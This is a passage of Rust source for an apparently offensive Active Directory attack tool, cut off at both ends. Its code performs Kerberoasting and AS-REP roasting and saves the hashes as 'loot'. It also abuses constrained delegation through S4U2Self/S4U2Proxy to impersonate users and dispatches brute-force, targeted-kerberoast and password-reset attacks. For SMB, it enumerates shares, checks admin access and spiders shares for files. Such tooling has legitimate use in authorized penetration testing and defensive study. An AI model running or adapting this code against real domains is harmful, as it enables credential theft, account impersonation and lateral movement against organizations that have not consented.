                        ckpt_single.record(target_spn, "hash", Some(hash.hash_string.clone()));
                    }
                    Err(e) => {
                        println!();
                        println!("{} {}: {}", "[-]".red(), target_spn, e);
                        ckpt_single.record(target_spn, "error", Some(e.to_string()));
                    }
                }
            }
            ckpt_single.save();
            println!();
            if success {
                let _ = std::fs::remove_file(&ckpt_path_single);
                let hash_file = match crate::loot::save_text("kerberoast", &all_hashes) {
                    Ok(p) => p,
                    Err(_) => std::path::PathBuf::from("./loot/kerberoast_hashes.txt"),
                };
                banner::print_success(&format!(
                    "Kerberoast hashes written to {}",
                    hash_file.display()
                ));
            } else {
                banner::print_fail("No hashes obtained");
                return 1;
            }
        }
        KerberosAction::AsrepRoast {
            userlist,
            resume,
            checkpoint,
        } => {
            use overthrone_core::checkpoint::Checkpoint;
            use overthrone_core::proto::kerberos;
            let _ = crate::loot::ensure_loot_dir();
            let output_path = crate::loot::timestamped_path("asrep", "txt");
            let userlist = userlist.as_deref().or(cli.user_list.as_deref());
            let dc = match require_dc(cli) {
                Ok(d) => d,
                Err(e) => return e,
            };

            let roast_users = |users: Vec<String>, domain: String| {
                let dc = dc.clone();
                let output_path = output_path.clone();
                async move {
                    if users.is_empty() {
                        banner::print_fail("No usernames provided for AS-REP roasting");
                        return 1;
                    }

                    let ckpt_path = checkpoint
                        .clone()
                        .map(std::path::PathBuf::from)
                        .unwrap_or_else(|| {
                            overthrone_core::checkpoint::checkpoint_path(
                                None,
                                "asrep-roast",
                                &domain,
                                &dc,
                            )
                        });
                    let do_resume = resume && ckpt_path.exists();
                    if do_resume {
                        println!(
                            " Resuming AS-REP roast from checkpoint: {} ({} prior results)",
                            ckpt_path.display(),
                            std::fs::read_to_string(&ckpt_path)
                                .ok()
                                .and_then(|s| {
                                    serde_json::from_str::<serde_json::Value>(&s)
                                        .ok()
                                        .and_then(|v| v["results"].as_array().map(|a| a.len()))
                                })
                                .unwrap_or(0)
                        );
                    }
                    let mut ckpt = Checkpoint::load_or_new(
                        &ckpt_path,
                        "asrep-roast",
                        &dc,
                        &domain,
                        users.len(),
                    );

                    let mut hash_count: usize = 0;
                    // Restore prior count
                    for entry in ckpt.results() {
                        if entry.status == "hash" {
                            hash_count += 1;
                        }
                    }

                    let to_process: Vec<&str> = if do_resume {
                        let pending = ckpt.pending(&users);
                        if pending.is_empty() {
                            println!(" All users already processed -- using cached results.");
                        } else {
                            println!(
                                " {} users remain, skipping {} done",
                                pending.len(),
                                users.len() - pending.len()
                            );
                        }
                        pending
                    } else {
                        users.iter().map(|s| s.as_str()).collect()
                    };

                    let total = users.len();
                    for (i, user) in to_process.iter().enumerate() {
                        let progress = ckpt.processed_count() + i + 1;
                        print!("\r AS-REP roasting: [{}/{}] {} ", progress, total, user);
                        let _ = std::io::Write::flush(&mut std::io::stdout());

                        match kerberos::asrep_roast(&dc, &domain, user).await {
                            Ok(hash) => {
                                println!();
                                println!(
                                    " {} {}: {}",
                                    "[+]".green(),
                                    user.cyan(),
                                    &hash.hash_string[..80.min(hash.hash_string.len())]
                                );
                                if let Ok(mut f) = std::fs::OpenOptions::new()
                                    .create(true)
                                    .append(true)
                                    .open(&output_path)
                                {
                                    use std::io::Write;
                                    let _ = writeln!(f, "{}", hash.hash_string);
                                }
                                hash_count += 1;
                                ckpt.record(user, "hash", Some(hash.hash_string.clone()));
                            }
                            Err(e) => {
                                ckpt.record(user, "error", Some(e.to_string()));
                            }
                        }

                        if i > 0 && i % 20 == 0 {
                            ckpt.save();
                        }
                    }
                    ckpt.save();
                    println!();
                    // Clean up checkpoint on full success
                    if hash_count == ckpt.results().iter().filter(|e| e.status == "hash").count()
                        && hash_count > 0
                    {
                        let _ = std::fs::remove_file(&ckpt_path);
                    }

                    if hash_count > 0 {
                        banner::print_success(&format!(
                            "{} AS-REP hashes written to {}",
                            hash_count,
                            output_path.display()
                        ));
                        0
                    } else {
                        banner::print_fail("No AS-REP roastable accounts found");
                        1
                    }
                }
            };

            if let Some(path) = userlist {
                let domain = match cli.domain.as_deref() {
                    Some(domain) => domain.to_string(),
                    None => {
                        banner::print_fail("--domain is required for AS-REP roasting");
                        return 1;
                    }
                };

                let users: Vec<String> = match std::fs::read_to_string(path) {
                    Ok(content) => content
                        .lines()
                        .map(|line| line.trim().to_string())
                        .filter(|line| !line.is_empty())
                        .collect(),
                    Err(e) => {
                        banner::print_warn(&format!(
                            "Cannot read userlist {}: {}. Falling back to embedded list.",
                            path, e
                        ));
                        overthrone_hunter::userenum::embedded_usernames()
                    }
                };

                return roast_users(users, domain).await;
            }

            let domain = match cli.domain.as_deref() {
                Some(domain) => domain.to_string(),
                None => {
                    banner::print_fail("--domain is required for AS-REP roasting");
                    return 1;
                }
            };

            if let Some((username, secret, use_hash)) =
                cli.username.as_deref().and_then(|username| {
                    cli.nt_hash
                        .as_deref()
                        .map(|hash| (username.to_string(), hash.to_string(), true))
                        .or_else(|| {
                            cli.password
                                .as_deref()
                                .map(|password| (username.to_string(), password.to_string(), false))
                        })
                })
            {
                let hunt_config = overthrone_hunter::HuntConfig {
                    dc_ip: dc.clone(),
                    domain: domain.clone(),
                    username,
                    secret,
                    use_hash,
                    base_dn: None,
                    use_ldaps: false,
                    output_dir: output_path
                        .parent()
                        .unwrap_or(std::path::Path::new("./loot"))
                        .to_path_buf(),
                    concurrency: 10,
                    timeout: 30,
                    jitter_ms: 0,
                    tgt: None,
                };
                let ac = overthrone_hunter::asreproast::AsRepRoastConfig {
                    output_file: Some(output_path.clone()),
                    ..Default::default()
                };

                match overthrone_hunter::asreproast::run(&hunt_config, &ac).await {
                    Ok(result) => {
                        if result.hashes.is_empty() {
                            banner::print_fail("No AS-REP roastable accounts found");
                            return 1;
                        }
                        for h in &result.hashes {
                            println!(
                                "{} {}: {}",
                                "[+]".green(),
                                h.username.cyan(),
                                &h.hash_string[..80.min(h.hash_string.len())]
                            );
                        }
                        banner::print_success(&format!(
                            "{} AS-REP hashes written to {}",
                            result.hashes.len(),
                            output_path.display()
                        ));
                        return 0;
                    }
                    Err(e) => {
                        banner::print_fail(&format!("AS-REP roast failed: {}", e));
                        return 1;
                    }
                }
            }

            banner::print_warn(
                "No explicit LDAP bind credentials supplied; using embedded username fallback for AS-REP roasting.",
            );
            let users = overthrone_hunter::userenum::embedded_usernames();
            return roast_users(users, domain).await;
        }
        KerberosAction::GetTgs {
            spn,
            impersonate,
            altservice: _altservice,
            force_forwardable: _force_forwardable,
        } => {
            use overthrone_core::proto::kerberos;
            let creds = match require_creds(cli) {
                Ok(c) => c,
                Err(e) => return e,
            };
            let (secret, use_hash) = match creds.secret_and_hash_flag() {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&e);
                    return 1;
                }
            };
            // Get TGT first (with cache-first logic)
            let tgt = match crate::commands_impl::get_cached_tgt(
                &dc,
                &creds.domain,
                &creds.username,
                &secret,
                use_hash,
                false,
            )
            .await
            {
                Ok(t) => t,
                Err(e) => {
                    banner::print_fail(&format!("TGT request failed: {}", e));
                    return 1;
                }
            };

            if let Some(ref impersonate_user) = impersonate {
                // S4U2Self + S4U2Proxy flow (constrained delegation abuse)
                println!(
                    "{} S4U2Self: impersonating {}",
                    "[*]".cyan(),
                    impersonate_user.cyan()
                );

                // Step 1: S4U2Self -- get a ticket to self on behalf of impersonate_user
                let s4u2self_ticket = match kerberos::s4u2self(&dc, &tgt, impersonate_user).await {
                    Ok(t) => {
                        println!(
                            "{} S4U2Self ticket obtained for {}",
                            "[+]".green(),
                            impersonate_user.green()
                        );
                        t
                    }
                    Err(e) => {
                        banner::print_fail(&format!("S4U2Self failed: {}", e));
                        return 1;
                    }
                };

                // Step 2: S4U2Proxy -- get a ticket to the target SPN as impersonate_user
                println!(
                    "{} S4U2Proxy: requesting ticket for {} as {}",
                    "[*]".cyan(),
                    spn.cyan(),
                    impersonate_user.cyan()
                );
                let final_ticket =
                    match kerberos::s4u2proxy(&dc, &tgt, &s4u2self_ticket, &spn).await {
                        Ok(t) => {
                            println!(
                                "{} S4U2Proxy ticket obtained for {}",
                                "[+]".green(),
                                spn.green()
                            );
                            t
                        }
                        Err(e) => {
                            banner::print_fail(&format!("S4U2Proxy failed: {}", e));
                            return 1;
                        }
                    };

                // Save the ticket as .ccache
                let loot_dir = std::path::PathBuf::from("./loot");
                let _ = std::fs::create_dir_all(&loot_dir);
                let safe_spn = spn.replace('/', "_");
                let realm_upper = final_ticket.client_realm.to_uppercase();
                let kirbi_path = loot_dir.join(format!(
                    "{}@{}_{}.kirbi",
                    impersonate_user, safe_spn, realm_upper
                ));
                let kirbi_bytes = kerberos::tgd_to_kirbi(&final_ticket);
                if std::fs::write(&kirbi_path, &kirbi_bytes).is_ok() {
                    println!("{} Saved ticket to {}", "->".cyan(), kirbi_path.display());
                }

                // Also export KRB5CCNAME path
                println!(
                    "{} Tip: export KRB5CCNAME={}",
                    "[*]".bright_black(),
                    kirbi_path.display()
                );
                banner::print_success(&format!(
                    "Constrained delegation ticket: {} -> {}",
                    impersonate_user, spn
                ));
            } else {
                // Standard TGS request (no impersonation)
                match kerberos::request_service_ticket(&dc, &tgt, &spn).await {
                    Ok(st) => {
                        println!(
                            "{} Service ticket for {} obtained",
                            "[+]".green(),
                            spn.cyan()
                        );
                        let loot_dir = std::path::PathBuf::from("./loot");
                        let _ = std::fs::create_dir_all(&loot_dir);
                        let safe_spn = spn.replace('/', "_");
                        let kirbi_path = loot_dir.join(format!("{}_tgs.kirbi", safe_spn));
                        if let Ok(mut f) = std::fs::File::create(&kirbi_path) {
                            use kerberos_asn1::Asn1Object;
                            use std::io::Write;
                            let _ = f.write_all(&st.ticket.build());
                            println!("{} Saved to {}", "->".cyan(), kirbi_path.display());
                        }
                        banner::print_success("TGS obtained");
                    }
                    Err(e) => {
                        banner::print_fail(&format!("TGS request failed: {}", e));
                        return 1;
                    }
                }
            }
        }
        KerberosAction::GetTgt => {
            use overthrone_core::cred_cache::CredCache;
            use overthrone_core::proto::kerberos;
            let creds = match require_creds(cli) {
                Ok(c) => c,
                Err(e) => return e,
            };
            let (secret, use_hash) = match creds.secret_and_hash_flag() {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&e);
                    return 1;
                }
            };

            match crate::commands_impl::get_cached_tgt(
                &dc,
                &creds.domain,
                &creds.username,
                &secret,
                use_hash,
                false,
            )
            .await
            {
                Ok(tgt) => {
                    println!(
                        "{} TGT {} for {}@{}",
                        "[+]".green(),
                        "obtained".cyan(),
                        tgt.client_principal.cyan(),
                        tgt.client_realm.cyan()
                    );

                    let loot_dir = std::path::PathBuf::from("./loot");
                    let _ = std::fs::create_dir_all(&loot_dir);
                    let kirbi_path = loot_dir.join("tgt.kirbi");
                    let kirbi_bytes = kerberos::tgd_to_kirbi(&tgt);
                    if std::fs::write(&kirbi_path, &kirbi_bytes).is_ok() {
                        println!("{} Saved to {}", "->".cyan(), kirbi_path.display());
                    }

                    let cache = CredCache::new();
                    let _ = cache.save_tgt(&tgt);

                    banner::print_success("TGT obtained");
                    return 0;
                }
                Err(e) => {
                    banner::print_fail(&format!("TGT request failed: {}", e));
                    return 1;
                }
            }
        }
        KerberosAction::AsReqSt { spn } => {
            let creds = match require_creds(cli) {
                Ok(c) => c,
                Err(e) => return e,
            };
            let (secret, use_hash) = match creds.secret_and_hash_flag() {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&e);
                    return 1;
                }
            };
            match crate::commands_impl::cmd_as_req_st(cli, &dc, &spn, &creds, use_hash, &secret)
                .await
            {
                Ok(()) => return 0,
                Err(e) => {
                    banner::print_fail(&format!("AS-Requested ST failed: {e}"));
                    return 1;
                }
            }
        }
        KerberosAction::BreakFast {
            ref target,
            ref machine_name,
            ref machine_hash,
        } => {
            return commands_impl::cmd_breakfast(
                cli,
                &dc,
                target,
                machine_name.as_deref(),
                machine_hash.as_deref(),
            )
            .await;
        }
        KerberosAction::Asktgt => {
            return commands_impl::cmd_asktgt(cli, &dc).await;
        }
        KerberosAction::Asktgs { spn, impersonate } => {
            // Inline GetTgs logic with impersonate support
            use overthrone_core::proto::kerberos;
            let creds = match require_creds(cli) {
                Ok(c) => c,
                Err(e) => return e,
            };
            let (secret, use_hash) = match creds.secret_and_hash_flag() {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&e);
                    return 1;
                }
            };
            let tgt = match crate::commands_impl::get_cached_tgt(
                &dc,
                &creds.domain,
                &creds.username,
                &secret,
                use_hash,
                false,
            )
            .await
            {
                Ok(t) => t,
                Err(e) => {
                    banner::print_fail(&format!("TGT request failed: {}", e));
                    return 1;
                }
            };
            if let Some(ref impersonate_user) = impersonate {
                println!(
                    "{} S4U2Self: impersonating {}",
                    "[*]".cyan(),
                    impersonate_user.cyan()
                );
                let s4u2self_ticket = match kerberos::s4u2self(&dc, &tgt, impersonate_user).await {
                    Ok(t) => {
                        println!(
                            "{} S4U2Self obtained for {}",
                            "[+]".green(),
                            impersonate_user.green()
                        );
                        t
                    }
                    Err(e) => {
                        banner::print_fail(&format!("S4U2Self failed: {}", e));
                        return 1;
                    }
                };
                println!(
                    "{} S4U2Proxy: requesting ticket for {} as {}",
                    "[*]".cyan(),
                    spn.cyan(),
                    impersonate_user.cyan()
                );
                let final_ticket =
                    match kerberos::s4u2proxy(&dc, &tgt, &s4u2self_ticket, &spn).await {
                        Ok(t) => {
                            println!("{} S4U2Proxy obtained for {}", "[+]".green(), spn.green());
                            t
                        }
                        Err(e) => {
                            banner::print_fail(&format!("S4U2Proxy failed: {}", e));
                            return 1;
                        }
                    };
                let loot_dir = std::path::PathBuf::from("./loot");
                let _ = std::fs::create_dir_all(&loot_dir);
                let safe_spn = spn.replace('/', "_");
                let realm_upper = final_ticket.client_realm.to_uppercase();
                let kirbi_path = loot_dir.join(format!(
                    "{}@{}_{}.kirbi",
                    impersonate_user, safe_spn, realm_upper
                ));
                let kirbi_bytes = kerberos::tgd_to_kirbi(&final_ticket);
                if std::fs::write(&kirbi_path, &kirbi_bytes).is_ok() {
                    println!("{} Saved ticket to {}", "->".cyan(), kirbi_path.display());
                }
                println!(
                    "{} Tip: export KRB5CCNAME={}",
                    "[*]".bright_black(),
                    kirbi_path.display()
                );
                banner::print_success(&format!(
                    "Constrained delegation ticket: {} -> {}",
                    impersonate_user, spn
                ));
            } else {
                match kerberos::request_service_ticket(&dc, &tgt, &spn).await {
                    Ok(st) => {
                        println!(
                            "{} Service ticket for {} obtained",
                            "[+]".green(),
                            spn.cyan()
                        );
                        let loot_dir = std::path::PathBuf::from("./loot");
                        let _ = std::fs::create_dir_all(&loot_dir);
                        let safe_spn = spn.replace('/', "_");
                        let kirbi_path = loot_dir.join(format!("{}_tgs.kirbi", safe_spn));
                        if let Ok(mut f) = std::fs::File::create(&kirbi_path) {
                            use kerberos_asn1::Asn1Object;
                            use std::io::Write;
                            let _ = f.write_all(&st.ticket.build());
                            println!("{} Saved to {}", "->".cyan(), kirbi_path.display());
                        }
                        banner::print_success("TGS obtained");
                    }
                    Err(e) => {
                        banner::print_fail(&format!("TGS request failed: {}", e));
                        return 1;
                    }
                }
            }
            return 0;
        }
        KerberosAction::Brute {
            ref wordlist,
            stop_on_success,
            asrep_only,
            delay,
            jitter,
        } => {
            return commands_impl::cmd_kerberos_brute(
                cli,
                &dc,
                wordlist,
                stop_on_success,
                asrep_only,
                delay,
                jitter,
            )
            .await;
        }
        KerberosAction::TargetedKerberoast {
            ref target_user,
            ref fake_spn,
            cleanup,
            downgrade_rc4,
        } => {
            return commands_impl::cmd_targeted_kerberoast(
                cli,
                &dc,
                target_user,
                fake_spn.as_deref(),
                cleanup,
                downgrade_rc4,
            )
            .await;
        }
        KerberosAction::Kpasswd {
            ref target_user,
            ref new_password,
            reset,
        } => {
            return commands_impl::cmd_kpasswd(
                cli,
                &dc,
                target_user.as_deref(),
                new_password,
                reset,
            )
            .await;
        }
        KerberosAction::Describe { ref file } => {
            return commands_impl::cmd_describe_ticket(cli, file, None).await;
        }
        KerberosAction::UserEnum { .. } => {
            // Handled above before credential check (zero-knowledge, no creds needed)
            eprintln!(
                "[!] Internal error: KerberosAction::UserEnum should have been handled before credential check"
            );
            return 1;
        }
    }
    0
}

/// Split a `--path` / `--remote` value into `(share, path inside the share)`.
///
/// The first component is the share name, which is the convention every SMB
/// subcommand documents (`C$/Users`, `SYSVOL/LAINOSCP.local`). A bare name is
/// therefore the *share itself*: `--path SYSVOL` lists the root of `SYSVOL`. It
/// used to be treated as a path inside `C$`, so asking for a share
/// tree-connected to a share the user never named and reported whatever that
/// share happened to allow. Leading and doubled separators are ignored, so
/// `//SYSVOL/scripts` and `\SYSVOL\scripts` mean the same as `SYSVOL/scripts`.
///
/// Returns `None` -- after saying why -- when there is no share name to use.
fn split_share_path(input: &str) -> Option<(&str, &str)> {
    let trimmed = input.trim().trim_start_matches(['/', '\\']);
    let (share, path) = match trimmed.split_once(['/', '\\']) {
        Some((share, path)) => (share, path.trim_start_matches(['/', '\\'])),
        None => (trimmed, ""),
    };
    if share.is_empty() {
        banner::print_fail(&format!(
            "'{input}' has no share name -- use <share>/<path>, e.g. C$/Users/file.txt or \
             SYSVOL/LAINOSCP.local"
        ));
        return None;
    }
    Some((share, path))
}

/// Render `\\host\share\path` for display; an empty `path` is the share root.
///
/// Every path the SMB commands print goes through this, so a walk, a listing
/// and a download all name the same file the same way.
fn unc(target: &str, share: &str, path: &str) -> String {
    let mut out = format!(r"\\{target}\{share}");
    let path = path.trim_matches(['/', '\\']);
    if !path.is_empty() {
        out.push('\\');
        out.push_str(&path.replace('/', "\\"));
    }
    out
}

/// True when `data` looks like UTF-16LE text.
///
/// Windows writes its policy and registry text (`.inf`, `.pol`, `GPT.INI`, SAM
/// exports) as UTF-16LE, so a content search that only tries UTF-8 silently
/// misses every match in them. The BOM is authoritative; without one, a stream
/// whose odd bytes are mostly zero is UTF-16LE ASCII.
fn looks_utf16le(data: &[u8]) -> bool {
    if data.starts_with(&[0xFF, 0xFE]) {
        return true;
    }
    if data.len() < 8 {
        return false;
    }
    let pairs = data.len() / 2;
    let zero_high_bytes = data
        .iter()
        .step_by(2)
        .zip(data.iter().skip(1).step_by(2))
        .filter(|(_, hi)| *hi == &0)
        .count();
    zero_high_bytes * 100 / pairs >= 30
}

/// Decode file bytes into text for content search, honouring UTF-16LE/BE and
/// falling back to UTF-8. Always lossy, never fails.
fn decode_text(data: &[u8]) -> String {
    if data.starts_with(&[0xFE, 0xFF]) {
        let body = &data[2..];
        let units: Vec<u16> = body
            .iter()
            .step_by(2)
            .zip(body.iter().skip(1).step_by(2))
            .map(|(&lo, &hi)| u16::from_be_bytes([lo, hi]))
            .collect();
        return String::from_utf16_lossy(&units);
    }
    if looks_utf16le(data) {
        let body = data.strip_prefix(&[0xFF, 0xFE]).unwrap_or(data);
        let units: Vec<u16> = body
            .iter()
            .step_by(2)
            .zip(body.iter().skip(1).step_by(2))
            .map(|(&lo, &hi)| u16::from_le_bytes([lo, hi]))
            .collect();
        return String::from_utf16_lossy(&units);
    }
    String::from_utf8_lossy(data).into_owned()
}

/// Byte count rendered for humans, keeping the exact value.
fn human_size(bytes: u64) -> String {
    const UNITS: [&str; 5] = ["B", "KiB", "MiB", "GiB", "TiB"];
    let mut value = bytes as f64;
    let mut unit = 0usize;
    while value >= 1024.0 && unit + 1 < UNITS.len() {
        value /= 1024.0;
        unit += 1;
    }
    if unit == 0 {
        format!("{bytes} B")
    } else {
        format!("{value:.1} {}", UNITS[unit])
    }
}

/// `0x0311` -> `SMB 3.1.1`, the dialect names SMB clients print.
fn dialect_label(dialect: u16) -> String {
    match dialect {
        0x0202 => "SMB 2.0.2".to_string(),
        0x0210 => "SMB 2.1".to_string(),
        0x0300 => "SMB 3.0".to_string(),
        0x0302 => "SMB 3.0.2".to_string(),
        0x0311 => "SMB 3.1.1".to_string(),
        other => format!("0x{other:04X}"),
    }
}

/// One-line host summary in the shape `nxc smb <host>` prints.
///
/// Every field is read off the wire: the OS build comes from the `Version`
/// field the server itself put in its NTLM challenge (falling back to the
/// release implied by the LDAP domain functionality level when the server
/// withholds it), name/domain come from the challenge `AV_PAIR`s, and
/// signing/dialect come from our own negotiate.
async fn smb_host_banner(target: &str, smb: &overthrone_core::proto::smb::SmbSession) -> String {
    let identity = overthrone_core::proto::smb2::Smb2Connection::probe_server_identity(target)
        .await
        .ok();

    let os = match identity.as_ref().and_then(|i| i.os_version) {
        Some(v) => v.product_string(),
        None => {
            let level = overthrone_core::proto::ldap::probe_rootdse_raw(target, false)
                .await
                .ok()
                .and_then(|r| r.domain_functionality)
                .and_then(|s| s.parse::<u32>().ok());
            match level {
                Some(l) => {
                    overthrone_core::proto::ldap::domain_functionality_release(l).to_string()
                }
                None => "Windows (version not disclosed)".to_string(),
            }
        }
    };

    // NetBIOS name first, then the FQDN: `nxc smb <host>` prints `name:DC01`
    // next to `domain:LAINOSCP.local`, and the short name is what the server
    // calls itself elsewhere in its own output.
    let name = identity
        .as_ref()
        .and_then(|i| i.computer_name.clone())
        .or_else(|| identity.as_ref().and_then(|i| i.dns_computer_name.clone()))
        .unwrap_or_else(|| "?".to_string());
    let domain = identity
        .as_ref()
        .and_then(|i| i.dns_domain_name.clone())
        .or_else(|| identity.as_ref().and_then(|i| i.domain_name.clone()))
        .unwrap_or_else(|| "?".to_string());

    let diag = smb.signing_diagnostics().await;
    let signing = match diag.as_ref() {
        Some(d) if d.signing_required => "True".red().bold().to_string(),
        Some(_) => "False".to_string(),
        None => "unknown".to_string(),
    };
    let dialect = diag
        .as_ref()
        .map(|d| dialect_label(d.dialect))
        .unwrap_or_else(|| "unknown".to_string());
    let smbv1 = match crate::commands::nxc::probe_smb1(target).await {
        Some(true) => "True".red().bold().to_string(),
        Some(false) => "False".to_string(),
        None => "unknown".to_string(),
    };

    format!(
        "{os} (name:{name}) (domain:{domain}) (signing:{signing}) (SMBv1:{smbv1}) \
         (dialect:{dialect})"
    )
}

// cmd_smb
async fn cmd_smb(cli: &Cli, action: SmbAction) -> i32 {
    banner::print_module_banner("SMB");

    // Try to resolve credentials; if none provided, use anonymous/null session
    let creds_result = require_creds_silent(cli);
    let creds = match &creds_result {
        Ok(c) => Some(c.clone()),
        Err(_) => None,
    };

    // Helper closure to connect -- tries credentialed first, falls back to anonymous
    let smb_connect = |target: &str| {
        let creds_clone = creds.clone();
        let target = target.to_string();
        async move {
            if let Some(ref creds) = creds_clone {
                // Check for Kerberos ticket auth first
                if let auth::AuthData::KerberosTicket(ref ticket_path) = creds.auth {
                    let ticket =
                        overthrone_core::proto::smb::KerberosTicket::from_kirbi(ticket_path)
                            .map_err(|e| {
                                overthrone_core::OverthroneError::Auth(format!(
                                    "Failed to load Kerberos ticket: {}",
                                    e
                                ))
                            })?;
                    return overthrone_core::proto::smb::SmbSession::connect_with_ticket(
                        &target,
                        &creds.domain,
                        &creds.username,
                        ticket,
                    )
                    .await;
                }
                // Password or hash auth
                match creds.secret_and_hash_flag() {
                    Ok((secret, use_hash)) => {
                        if use_hash {
                            overthrone_core::proto::smb::SmbSession::connect_with_hash(
                                &target,
                                &creds.domain,
                                &creds.username,
                                &secret,
                            )
                            .await
                        } else {
                            overthrone_core::proto::smb::SmbSession::connect(
                                &target,
                                &creds.domain,
                                &creds.username,
                                &secret,
                            )
                            .await
                        }
                    }
                    Err(_) => {
                        // Other unsupported auth -- try anonymous
                        overthrone_core::proto::smb::SmbSession::connect_anonymous(&target).await
                    }
                }
            } else {
                // No credentials provided -- use anonymous/null session
                overthrone_core::proto::smb::SmbSession::connect_anonymous(&target).await
            }
        }
    };

    match action {
        SmbAction::Shares { target } => {
            let smb = match smb_connect(&target).await {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("SMB connect to {}: {}", target, e));
                    return 1;
                }
            };
            // Host banner in the same shape `nxc smb <host>` prints, then the
            // credential the session was opened with, then the enumeration.
            println!(
                "  {} {}",
                "[*]".cyan(),
                smb_host_banner(&target, &smb).await
            );
            match &creds {
                Some(c) => {
                    let secret = match &c.auth {
                        auth::AuthData::Password(p) => p.clone(),
                        auth::AuthData::NtlmHash(h) => h.clone(),
                        auth::AuthData::KerberosTicket(_) => "(kerberos ticket)".to_string(),
                    };
                    let domain = if c.domain.is_empty() {
                        target.clone()
                    } else {
                        c.domain.clone()
                    };
                    println!(
                        "  {} {}\\{}:{}",
                        "[+]".green().bold(),
                        domain,
                        c.username,
                        secret
                    );
                }
                None => println!(
                    "  {} {} -- {}",
                    "[-]".red(),
                    target,
                    "no credentials supplied, using an anonymous session".dimmed()
                ),
            }
            println!("  {} Enumerated shares", "[*]".cyan());
            // Enumerate shares for real through SRVSVC NetShareEnumAll and
            // report the server's own type and remark for each one, then verify
            // read and write access with a tree connect and a write probe --
            // the same columns `smbclient -L` and `netexec smb --shares` show.
            let shares = smb.enumerate_accessible_shares().await;
            if shares.iter().any(|s| !s.enumerated) {
                banner::print_warn(&format!(
                    "SRVSVC share enumeration on {} was unavailable; the rows below are \
                     well-known share names probed with a real tree connect, not a server \
                     enumeration",
                    target
                ));
            }
            println!(
                "\n {:<22} {:<7} {:<13} {}",
                "Share".bold(),
                "Type".bold(),
                "Permissions".bold(),
                "Remark".bold()
            );
            println!(" {}", "-".repeat(76));
            for s in &shares {
                // Pad before colouring: ANSI escapes would otherwise count as
                // column width and push the following columns out of line.
                let permissions = match (s.readable, s.writable) {
                    (_, true) => format!("{:<13}", "READ,WRITE").green(),
                    (true, false) => format!("{:<13}", "READ").green(),
                    (false, false) => format!("{:<13}", "-").red(),
                };
                // `share_type` is the real `SHARE_INFO_1` type from SRVSVC
                // (Disk/IPC/Print/Device); `*` marks an administrative share.
                let share_type = format!(
                    "{}{}",
                    s.share_type,
                    if s.is_admin_share { "*" } else { "" }
                );
                let remark = if s.remark.is_empty() {
                    "-".dimmed().to_string()
                } else {
                    s.remark.clone()
                };
                println!(
                    " {:<22} {:<7} {:<13} {}",
                    s.share_name, share_type, permissions, remark
                );
            }
            banner::print_success(&format!(
                "{} shares found, {} readable, {} writable",
                shares.len(),
                shares.iter().filter(|s| s.readable).count(),
                shares.iter().filter(|s| s.writable).count()
            ));
        }
        SmbAction::Admin { targets } => {
            // targets is a comma-separated string
            let target_list: Vec<&str> = targets.split(',').map(|t| t.trim()).collect();
            for target in &target_list {
                let smb = match smb_connect(target).await {
                    Ok(s) => s,
                    Err(e) => {
                        println!("{} {}: {}", "[-]".red(), target, e);
                        continue;
                    }
                };
                let result = smb.check_admin_access().await;
                if result.has_admin {
                    println!(
                        "{} {} -- {}",
                        "[+]".green(),
                        target.bold(),
                        "ADMIN".green().bold()
                    );
                } else {
                    println!("{} {} -- {}", "[-]".red(), target, "no admin".dimmed());
                }
            }
            banner::print_success("Admin check completed");
        }
        SmbAction::Spider {
            target,
            extensions,
            share,
            grep,
            regex,
            output_dir,
            max_depth,
            show_dirs,
        } => {
            let ext_list: Vec<String> = extensions
                .split(',')
                .map(|s| s.trim().to_lowercase())
                .filter(|s| !s.is_empty())
                .collect();

            let content_search = grep.is_some() || regex.is_some();
            let re = if let Some(ref p) = regex {
                match regex::RegexBuilder::new(p).case_insensitive(true).build() {
                    Ok(r) => Some(r),
                    Err(e) => {
                        banner::print_fail(&format!("Invalid regex pattern: {e}"));
                        return 1;
                    }
                }
            } else {
                None
            };

            let keyword = grep.as_ref().map(|k| k.to_lowercase());

            if let Some(ref dir) = output_dir
                && let Err(e) = std::fs::create_dir_all(dir)
            {
                banner::print_fail(&format!("Cannot create output dir {}: {}", dir, e));
                return 1;
            }

            // State the real filter state: with no --extensions there is no
            // extension filter at all, rather than an implied "interesting" list.
            let mut search_desc = if ext_list.is_empty() {
                "no extension filter (every file)".to_string()
            } else {
                format!("extensions: {}", ext_list.join(", "))
            };
            if content_search {
                if let Some(ref k) = grep {
                    search_desc = format!("{} | grep: {}", search_desc, k);
                }
                if let Some(ref r) = regex {
                    search_desc = format!("{} | regex: {}", search_desc, r);
                }
            }

            println!(
                "{} Spidering shares on: {} (filtering: {})",
                "".bright_black(),
                target.cyan(),
                search_desc.yellow()
            );

            let smb = match smb_connect(&target).await {
                Ok(s) => s,
                Err(e) => {
                    banner::print_fail(&format!("SMB connect: {}", e));
                    return 1;
                }
            };

            // Which shares to walk. Names passed to `--share` are used verbatim;
            // otherwise the walk covers every share the *server* advertises as a
            // readable disk share. There is no baked-in candidate list -- a
            // hard-coded list is exactly what made the old spider report "no
            // files" on hosts whose share names it had not guessed.
            let share_names: Vec<String> = match &share {
                Some(list) => list
                    .split(',')
                    .map(|s| s.trim().to_string())
                    .filter(|s| !s.is_empty())
                    .collect(),
                None => smb
                    .enumerate_accessible_shares()
                    .await
                    .iter()
                    .filter(|s| s.readable && s.share_type != "IPC")
                    .map(|s| s.share_name.clone())
                    .collect(),
            };
            if share_names.is_empty() {
                banner::print_fail(
                    "No share to spider -- the server advertised no readable share and no --share \
                     was given",
                );
                return 1;
            }

            let mut total_found = 0usize;
            let mut total_files = 0usize;
            let mut total_dirs = 0usize;
            let mut content_matches = 0usize;
            let mut downloaded = 0usize;
            let mut list_errors = 0usize;
            let mut shares_walked = 0usize;

            for share in &share_names {
                if !smb.check_share_read(share).await {
                    println!(
                        " {} {} -- {}",
                        "!".red().bold(),
                        unc(target.as_str(), share, ""),
                        "not readable, skipped".dimmed()
                    );
                    continue;
                }
                shares_walked += 1;
                println!(
                    " {} \\\\{}\\{}",
                    ">".bright_black(),
                    target.cyan(),
                    share.yellow()
                );

                // Walk of the share with explicit depth tracking. `queue.pop()`
                // drains the deepest discovered directory first, so a deep tree
                // still reports its shallow files early.
                let mut queue: Vec<(String, usize)> = vec![(String::new(), 0)];
                let mut files_here = 0usize;
                let mut dirs_here = 0usize;
